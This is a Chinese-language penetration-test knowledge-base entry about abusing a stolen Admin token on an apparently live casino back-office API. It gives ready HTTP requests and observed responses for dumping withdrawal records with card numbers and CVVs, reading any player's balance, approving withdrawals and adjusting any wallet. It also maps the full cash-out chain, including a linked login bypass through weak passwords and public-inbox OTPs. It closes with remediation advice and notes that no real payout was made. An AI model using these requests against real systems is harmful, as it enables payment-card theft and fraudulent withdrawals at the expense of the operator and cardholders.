# 后台 Admin token 之后的资金面：提现数据 + 审批放款 + 任意调账

> 本条不重复"怎么拿 token"。拿 token 的完整链（弱口令 → base64 口令 → yopmail 取 OTP → verify-otp）
> 见知识库条目 `havanafortuna-bo-api-admin-login-base64-weak-password-otp-pu`（id=853）。
> 本条只解决：**token 到手后，出金链上还有哪些可复现的写原语，判据是什么，哪些是"已验证鉴权通过"而非"已到账"。**

## 0. 前置

- 生产 Admin accessToken，claims 对应 `adminUserId`，`AdminRole{name:"Admin", level:2}`、`path:"1.2"`。
- Cloudflare 前置：请求必须带浏览器 UA，`Origin: https://bo.<主域>`、`Referer: https://bo.<主域>/`。
- 无 token 的同一接口返回 `403 {"error":"UnAuthorize","code":3018}` —— 这是所有探针的差分基线。

## 1. 提现数据面：明文卡号 / CVV 直接回显（PCI 违规）

```http
GET /api/v1/reports/withdraw-requests?page=1&limit=3 HTTP/1.1
Host: bo-api.<主域>
Authorization: Bearer <accessToken>
Origin: https://bo.<主域>
Referer: https://bo.<主域>/
```

实测 200，结构（真实值已脱敏）：

```json
{"data":{"withdrawRequests":[{
  "id":2477,"userId":"18127","status":"Pending","amount":45,
  "User":{"username":"<user>","email":"<email>"},
  "Transactions":[{"moreDetails":{
     "paymentMethod":"BASIC_CARD",
     "card":{"cardNumber":"487917******0960",
             "expiryMonth":"05","expiryYear":"2027",
             "cardholderName":"<holder>",
             "cardSecurityCode":"***"}}}]}]}}
```

判据：`moreDetails.card.cardNumber` 为 16 位完整值且 `cardSecurityCode` 为 3 位明文（不是掩码、不是 token），
即该接口可批量导出生产持卡人 PAN/CVV。分页 `page`/`limit` 可翻全量。

## 2. 出款限额与总开关

```http
GET /api/v1/settings HTTP/1.1
Authorization: Bearer <accessToken>
```

实测关键字段（目标当前配置，仅作判据参考，复测以实际返回为准）：

- `WITHDRAWAL_LIMITS = {minAmount: 100, maxAmountWithoutRequest: 0}`
  → 单笔下限 100；`maxAmountWithoutRequest=0` 表示**不存在免审批自动放款额度，全部需人工审批**。
  这也是为什么审批接口是唯一的放款闸门：拿到它等于拿到出金最后一环。
- `KILL_SWITCH.enabled = false` → 无全局止血开关生效。

## 3. 任意玩家余额

```http
GET /api/v1/wallet/get-balance?userId=18127 HTTP/1.1
Authorization: Bearer <accessToken>
```

实测 200：`{"currency":"USD","availableAmount":1317,"pendingAmount":1317,"postedAmount":2039}`
判据：能按任意 `userId` 取余额，说明该 token 的数据面不受"仅自己负责的玩家"限制。

## 4. 写原语 A：审批放款 `/wallet/approve/withdrawal`

```http
POST /api/v1/wallet/approve/withdrawal HTTP/1.1
Host: bo-api.<主域>
Authorization: Bearer <accessToken>
Content-Type: application/json

{"withdrawalId":99999999}
```

实测 `HTTP 400 {"errors":{"statusCode":400,"error":"WithdrawRequestNotFound","code":3039}}`。

**判读要点（最容易看错的一步）：**

| 返回 | 含义 |
|---|---|
| `403 {"error":"UnAuthorize","code":3018}` | 鉴权没过（没带 token / 过期 / 角色不够） |
| `400 WithdrawRequestNotFound (3039)` | **鉴权已过**，请求已进入放款业务层，只因 id 不存在而失败 |
| 200 / 业务成功 | 真实放款已触发 |

所以 3039 就是"授权通过"的阳性判据。**不要用生产上真实存在的 Pending id 做探针**——那一下就是真实出款。

## 5. 写原语 B：任意调账 `/wallet/manage-wallet`

```http
POST /api/v1/wallet/manage-wallet HTTP/1.1
Authorization: Bearer <accessToken>
Content-Type: application/json

{}
```

实测 `HTTP 400 RequestValidationError(1002)`，`description.body` 明确要求：

```
data must have required property 'userId'
data must have required property 'amount'
data must have required property 'purpose'
```

即鉴权已过，只差参数。补全 `{userId, amount, purpose}` 即可给任意玩家加/减钱包余额。
`purpose` 为枚举（实测报错中出现的合法值）：`purchase`、`redeem`、`redeem_refund`、`bonus_campaign`、
`bonus_cash`、`bonus_purchase`、`bonus_deposit`、`bonus_referral`、`bonus_to_cash`、`bonus_forfeit`、
`bonus_win`、`bonus_drop`、`bonus_rackback`、`bonus_vip` 等。

## 6. 由此形成的出金链（能力侧还原）

```
弱口令 + 公开邮箱 OTP → Admin token（kb 853）
      ├─ /wallet/manage-wallet        → 给目标玩家造/调余额（写原语 B）
      ├─ 玩家侧提现                     → 生成 Pending 提现单
      ├─ /reports/withdraw-requests   → 读出该单 id（+ 明文卡数据）
      └─ /wallet/approve/withdrawal   → 审批放款（写原语 A）→ 通道出款
```

两个写原语都只做"是否管理员"的角色级校验，**没有操作级权限、没有二次 OTP、没有双人复核（maker-checker）**，
因此单个被接管的 Admin 账号即可独自走完审批环。

## 7. 边界与红线（必须如实记录）

- 本次只验证到**鉴权通过 + 业务层可达**：审批用不存在的 id 得 3039，调账用空 body 得 1002。
- **未**提交真实 Pending 提现单，**未**实际放款，**未**发生资金到账。结论应写成"具备能力/链路已还原"，
  不能写成"已出金成功"。真实到账证据需另取：放款后回查单状态、通道侧 payout 记录、收款方到账。
- 提现单金额字段（示例 amount=45）低于 `minAmount=100`，说明历史单/配置变更存在，判定限额时以 `/settings` 实时值为准。

## 8. 修复建议（按优先级）

1. 禁用/改密 QA 管理员账号，全员强口令；口令禁止仅 base64 传输。
2. 2FA 禁止投递公开一次性邮箱，改 TOTP/硬件密钥 + 邮箱域白名单。
3. 提现审批与调账加操作级 RBAC、二次 OTP、双人复核、金额上限、IP 白名单。
4. `reports/withdraw-requests` 响应禁止回显完整 PAN/CVV（掩码或仅存支付 token）。
5. 登录/OTP 加失败锁定与速率限制。
